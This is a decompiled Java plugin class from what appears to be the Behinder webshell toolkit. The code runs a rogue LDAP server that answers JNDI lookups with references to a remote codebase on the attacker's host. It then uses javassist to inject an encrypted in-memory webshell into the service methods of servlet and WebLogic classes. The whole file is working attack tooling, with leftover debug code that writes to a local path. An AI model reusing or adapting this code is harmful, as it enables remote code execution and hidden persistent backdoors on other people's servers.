/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java.plugin;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;
import java.io.FileOutputStream;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.ServerSocket;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import javassist.ByteArrayClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtField;
import javassist.CtMethod;
import net.rebeyond.behinder.core.Constants;
import net.rebeyond.behinder.utils.Utils;

public class tset
extends InMemoryOperationInterceptor {
    public static String action;
    public static String path;
    public static String port;
    public static String antiAgent;
    public static String decryptor;
    public static String decryptorName;
    private Map<String, Object> taskResult;
    private static final String LDAP_BASE = "dc=example,dc=com";
    private static String backAddress;
    private List<String> codeBaseList;
    private String serverType;
    private static Map<String, Map<String, Object>> targetClasses;
    private static Map<String, String> byteCodeMap;
    private static String responseBody;

    public tset(String serverType, List codeBaseList) {
        this.serverType = serverType;
        this.codeBaseList = codeBaseList;
    }

    public tset(List codeBaseList) {
        this.codeBaseList = codeBaseList;
    }

    public tset() {
    }

    public void execute(Map<String, Object> taskResult) throws Exception {
        System.out.println("execute");
        this.taskResult = taskResult;
        if (action.equals("start")) {
            ArrayList codeBaseList = new ArrayList();
            tset tset2 = new tset("web", codeBaseList);
        } else if (action.equals("stop")) {
            InMemoryDirectoryServer ldapServer = (InMemoryDirectoryServer)this.taskResult.get("ldapServer");
            ldapServer.shutDown(true);
            this.taskResult.remove("ldapServer");
            ServerSocket webServer = (ServerSocket)this.taskResult.get("webServer");
            webServer.close();
            taskResult.put("running", "false");
        }
    }

    public static void main(String[] args2) throws Exception {
        new tset().execute(null);
    }

    private void initCodeBase(int webListenPort) throws Exception {
        String[] ips = this.getInnerIp().split(" ");
        if (ips.length == 0) {
            throw new Exception("error in getting local ip");
        }
        for (String ip : ips) {
            this.codeBaseList.add(String.format("http://%s:%d/", ip, webListenPort));
        }
    }

    private String getCodeBase(String serverAddr) {
        for (String codeBase : this.codeBaseList) {
            if (codeBase.indexOf(serverAddr) <= 0) continue;
            return codeBase;
        }
        return null;
    }

    @Override
    public void processSearchResult(InMemoryInterceptedSearchResult result) {
        String serverAddress = result.getConnectedAddress();
        backAddress = serverAddress + ":" + result.getConnectedPort();
        String requestPath = result.getRequest().getBaseDN();
        System.out.println("requestPath:" + requestPath);
        String[] pathPartArr = requestPath.split("/");
        String payloadName = pathPartArr[0];
        String firstParam = pathPartArr[1];
        System.out.println("ldap className:" + payloadName);
        StringBuilder paramsBody = new StringBuilder();
        for (int i = 2; i < pathPartArr.length; ++i) {
            String pathPart = pathPartArr[i];
            paramsBody.append(URLDecoder.decode(pathPart));
        }
        System.out.println(paramsBody.toString());
        System.out.println(paramsBody.length());
        Entry entry = new Entry(payloadName);
        try {
            entry.addAttribute("javaClassName", Utils.getRandomAlpha(10));
            String codeBase = this.getCodeBase(serverAddress) + firstParam + "/" + URLEncoder.encode(paramsBody.toString());
            if (!codeBase.endsWith("/")) {
                codeBase = codeBase + "/";
            }
            entry.addAttribute("javaCodeBase", codeBase);
            System.out.println("codebase:" + codeBase);
            entry.addAttribute("objectClass", "javaNamingReference");
            entry.addAttribute("javaFactory", payloadName);
            result.sendSearchEntry(entry);
            result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
            this.taskResult.put("result", this.taskResult.get("result") + "\n[LDAP] Sending LDAP Entry with " + payloadName);
        } catch (Exception e1) {
            e1.printStackTrace();
        }
    }

    private String getInnerIp() {
        String ips = "";
        try {
            Enumeration<NetworkInterface> netInterfaces = NetworkInterface.getNetworkInterfaces();
            InetAddress ip = null;
            while (netInterfaces.hasMoreElements()) {
                NetworkInterface netInterface = netInterfaces.nextElement();
                Enumeration<InetAddress> addresses = netInterface.getInetAddresses();
                while (addresses.hasMoreElements()) {
                    ip = addresses.nextElement();
                    if (ip == null || !(ip instanceof Inet4Address)) continue;
                    ips = ips + ip.getHostAddress() + " ";
                }
            }
        } catch (Exception exception) {
            // empty catch block
        }
        ips = ips.replace("127.0.0.1", "").trim();
        return ips;
    }

    private byte[] warpDispatcher(String dispatcherName) throws Exception {
        byte[] classBody = Base64.getDecoder().decode(byteCodeMap.get(dispatcherName));
        HashMap<String, String> params = new HashMap<String, String>();
        params.put("backAddress", backAddress);
        return tset.getParamedClass(dispatcherName, classBody, params);
    }

    private static byte[] warpMemShell(String targetClassName, String targetClassBody) throws Exception {
        targetClassName = targetClassName.replace(".class", "").replace("/", ".").replaceFirst(".", "");
        targetClassBody = URLDecoder.decode(targetClassBody);
        System.out.println("targetClassName:" + targetClassName);
        System.out.println("targetClassBytes:" + Base64.getDecoder().decode(targetClassBody).length);
        ClassPool cp = ClassPool.getDefault();
        cp.insertClassPath(new ByteArrayClassPath(targetClassName, Base64.getDecoder().decode(targetClassBody)));
        CtClass targetClass = cp.get(targetClassName);
        System.out.println("targetClassName:" + targetClass.toString());
        Map<String, Object> targetClassMap = targetClasses.get(targetClassName);
        System.out.println("targetClassMap:" + targetClassMap);
        String methodName = targetClassMap.get("methodName").toString();
        List paramList = (List)targetClassMap.get("paramList");
        ArrayList<CtClass> paramClasses = new ArrayList<CtClass>();
        for (String className : paramList) {
            CtClass ctClass = cp.get(className);
            paramClasses.add(ctClass);
        }
        System.out.println("targetClass:" + targetClass);
        CtMethod ctMethod = targetClass.getDeclaredMethod(methodName, paramClasses.toArray(new CtClass[paramClasses.size()]));
        ctMethod.insertBefore(String.format(Constants.shellCodeWithDecrypt, path, decryptor, "Decrypt"));
        targetClass.detach();
        byte[] hackedClass = targetClass.toBytecode();
        HashMap<String, String> injectParam = new HashMap<String, String>();
        injectParam.put("className", targetClassName);
        injectParam.put("classBody", Base64.getEncoder().encodeToString(hackedClass));
        FileOutputStream os = new FileOutputStream("D:/fuck.class");
        os.write(tset.getParamedClass("MemShell", Base64.getDecoder().decode(byteCodeMap.get("MemShell")), injectParam));
        os.flush();
        os.close();
        return tset.getParamedClass("MemShell", Base64.getDecoder().decode(byteCodeMap.get("MemShell")), injectParam);
    }

    public static byte[] getParamedClass(String className, byte[] classBody, Map<String, String> paramsObj) throws Exception {
        ClassPool cp = ClassPool.getDefault();
        cp.insertClassPath(new ByteArrayClassPath(className, classBody));
        CtClass PocCls = cp.get(className);
        for (String name : paramsObj.keySet()) {
            String value = paramsObj.get(name);
            CtField ctField = PocCls.getDeclaredField(name);
            PocCls.removeField(ctField);
            PocCls.addField(ctField, CtField.Initializer.constant(value));
        }
        PocCls.setName(className);
        PocCls.detach();
        return PocCls.toBytecode();
    }

    private static void initMemshellTargetClassMap() {
        HashMap<String, Object> targetClassJavaxMap = new HashMap<String, Object>();
        targetClassJavaxMap.put("methodName", "service");
        ArrayList<String> paramJavaxClsStrList = new ArrayList<String>();
        paramJavaxClsStrList.add("javax.servlet.ServletRequest");
        paramJavaxClsStrList.add("javax.servlet.ServletResponse");
        targetClassJavaxMap.put("paramList", paramJavaxClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        HashMap<String, Object> targetClassJakartaMap = new HashMap<String, Object>();
        targetClassJakartaMap.put("methodName", "service");
        ArrayList<String> paramJakartaClsStrList = new ArrayList<String>();
        paramJakartaClsStrList.add("jakarta.servlet.ServletRequest");
        paramJakartaClsStrList.add("jakarta.servlet.ServletResponse");
        targetClassJakartaMap.put("paramList", paramJakartaClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        targetClasses.put("jakarta.servlet.http.HttpServlet", targetClassJakartaMap);
        HashMap<String, Object> targetClassWeblogicMap = new HashMap<String, Object>();
        targetClassWeblogicMap.put("methodName", "execute");
        ArrayList<String> paramWeblogicClsStrList = new ArrayList<String>();
        paramWeblogicClsStrList.add("javax.servlet.ServletRequest");
        paramWeblogicClsStrList.add("javax.servlet.ServletResponse");
        targetClassWeblogicMap.put("paramList", paramWeblogicClsStrList);
        targetClasses.put("weblogic.servlet.internal.ServletStubImpl", targetClassWeblogicMap);
    }

    static {
        path = "/memshell";
        port = "1389";
        decryptorName = "Decrypt";
        targetClasses = new HashMap<String, Map<String, Object>>();
        byteCodeMap = new HashMap<String, String>();
        responseBody = "HTTP/1.1 200 OK\r\nCache-Control: private, max-age=0, no-cache\r\nContent-Length: %d\r\nContent-Type: application/java-vm\r\n\r\n";
    }
}

